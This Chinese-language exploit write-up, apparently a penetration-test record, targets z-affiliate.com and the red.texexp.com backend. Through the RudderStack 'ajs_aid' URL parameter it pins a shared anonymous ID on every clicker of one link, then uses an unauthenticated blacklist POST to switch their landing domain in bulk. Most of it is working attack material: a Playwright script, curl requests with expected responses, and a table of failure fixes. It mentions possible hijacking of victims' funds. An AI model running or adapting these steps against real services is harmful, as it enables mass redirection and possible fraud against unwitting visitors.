# z-affiliate.com/link.html?ajs_aid= 预置 RudderStack anonId → 批量固定点击者落地域

> 适用：落地页内嵌 RudderStack rudder-sdk-js 且 processDataInUrl 开启，后端把 anonId 当 userId 调配置接口。
> 纪律：只用自造 v4 UUID；浏览器侧阻断所有非目标域；写入后必须回读。

## 0. 静态确认（1 个请求）

```bash
curl -sS 'https://<TARGET>/link.html' -o link.html
grep -oE 'rudder-sdk-js[^"]*|ajs_aid' link.html
# 也可在 JS bundle 里找：
#   F="ajs_aid"; t.get(F) && n.unshift(["setAnonymousId", t.get(F)])
# 命中即 processDataInUrl 会把 URL 参数 ajs_aid 直接交给 setAnonymousId()
```

## 1. 浏览器取证：ajs_aid 覆盖 anonId

```python
# pip install playwright && playwright install chromium
import uuid
from playwright.sync_api import sync_playwright

AID = "11111111-2222-4333-8444-555555555555"   # 自造 v4，勿用真实访客 id
URL = "https://<TARGET>/link.html?product=<任意>&ajs_aid=" + AID
seen = []

def handle(route):
    u = route.request.url
    if "red.texexp.com" in u:
        seen.append(u)          # 记录应用侧请求，不回源
        return route.abort()
    if "api.rudderstack.com" in u or "config" in u:
        # 本地合成最小响应，禁止把自造 id 外发到第三方
        return route.fulfill(status=200, content_type="application/json", body="{}")
    return route.abort() if "z-affiliate.com" not in u else route.continue_()

with sync_playwright() as p:
    b = p.chromium.launch()
    ctx = b.new_context()
    page = ctx.new_page()
    page.route("**/*", handle)
    page.goto(URL, wait_until="load")
    page.wait_for_timeout(6000)
    anon = page.evaluate("() => window.rudderanalytics && window.rudderanalytics.getAnonymousId()")
    ck = [c["value"] for c in ctx.cookies() if c["name"] == "rl_anonymous_id"]
    print("anonId =", anon)          # 期望 == AID
    print("cookie rl_anonymous_id =", ck)
    print("red 请求：")
    print("\n".join(seen))
    b.close()
```

判据：
- `getAnonymousId()` == AID；
- cookie `rl_anonymous_id` 为该值（值为 JSON 字符串形态）；
- `red.texexp.com/api/v2/domains?country=cn&userId=<AID>` 与 `POST /api/v2/blacklist` 出现在请求串里。
- 阴性对照：三个不带 `ajs_aid` 的全新 profile，anonId 应互异且为随机 v4，同一 profile 重载稳定。

## 2. 后端基线与写入（curl）

```bash
U=11111111-2222-4333-8444-555555555555
B=https://red.texexp.com

# 写前：拿 cn 默认域（同时拿到真实域 uuid）
curl -sk --noproxy '*' "$B/api/v2/domains?country=cn&userId=$U"
# -> {"name":"z-portal.solutions","id":"<cn 默认域 uuid>",...}

# 零鉴权写入：把该域 skip 掉
curl -sk --noproxy '*' -X POST "$B/api/v2/blacklist" \
  -H 'Content-Type: application/json' \
  -d "{\"userId\":\"$U\",\"skipId\":\"<cn 默认域 uuid>\"}"
# -> 200 {"message":"added to blacklist"}

sleep 15

# 唯一判据：回读
curl -sk --noproxy '*' "$B/api/v2/blacklist?userId=$U"
# -> {"blacklist":["<cn 默认域 uuid>"]}
curl -sk --noproxy '*' "$B/api/v2/domains?country=cn&userId=$U"
# -> {"name":"zportal.solutions","id":"39d898e1-..."}  域已切换

# 阴性对照
curl -sk --noproxy '*' "$B/api/v2/domains?country=cn&userId=22222222-3333-4444-8555-666666666666"
# -> 仍 z-portal.solutions；blacklist 为空
```

## 3. 为什么是"批量"

- 选域/黑名单按 `userId` 分桶；
- `ajs_aid` 让所有点击同一条链接的访客共用同一个 anonId（同一个桶）；
- 因此一次 POST 就覆盖全部点击者的落地域，无需逐个获取 anonId。

## 4. 失败面（都已实测踩过）

| 现象 | 原因 |
|---|---|
| POST 200 "added to blacklist" 但回读为空 | skipId 不是真实域 uuid（填了 name 字符串/占位符） |
| 写入后 domains 不变 | userId 不是合法 UUID，走兜底域 zportal.pro，不进入选择分支 |
| 完全看不到接口 | 走本地代理/mitm，拿到代理页；必须 `--noproxy '*'` |
| 403 | 部分边缘属性对 Chrome UA 拦截，curl 用默认 UA |

## 5. 边界

本条目只验证到"身份桶可被入口参数固定 + 单次写入批量生效"。是否真正劫持到受害者资金/提现，取决于落地域后续行为，未在本条内证明。
